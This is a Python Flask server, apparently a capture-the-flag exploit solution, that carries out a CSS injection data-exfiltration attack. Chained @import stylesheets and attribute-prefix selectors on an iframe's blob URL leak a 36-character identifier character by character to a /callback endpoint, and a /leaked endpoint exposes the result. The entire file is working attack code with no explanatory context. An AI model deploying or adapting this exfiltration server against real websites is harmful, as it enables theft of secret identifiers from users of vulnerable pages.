#!/usr/bin/env python3
from flask import Flask, Response, render_template, request
from threading import Condition

app = Flask(__name__)

# HOST = "http://localhost:8000"
HOST = "http://web"
ALPHABET = "abcdef0123456789-"
LENGTH = 36

leaked = ""
changed = Condition()


@app.route("/")
def index():
    global leaked
    with changed:
        leaked = ""
    return render_template("index.html", host=HOST)


@app.route("/style")
def style():
    n = int(request.args.get("n", -1))
    with changed:
        changed.wait_for(lambda: len(leaked) > n)
        current_leak = leaked

    return Response(
        f"""@import "/leak?leaked={current_leak}";
@import "/style?n={len(current_leak)}";
""",
        content_type="text/css",
    )


@app.route("/leak")
def leak():
    leaked = request.args.get("leaked")
    css = ""
    for c in ALPHABET:
        s = leaked + c
        css += f"""#reader-content iframe[src^='blob:{HOST}/{s}'] {{
background: url(/callback?value={s});
}}
"""
    return Response(
        css,
        content_type="text/css",
    )


@app.route("/callback")
def callback():
    global leaked
    with changed:
        leaked = request.args.get("value")
        changed.notify_all()
    return ""


@app.route("/leaked")
def get_leaked():
    return leaked


if __name__ == "__main__":
    app.run()
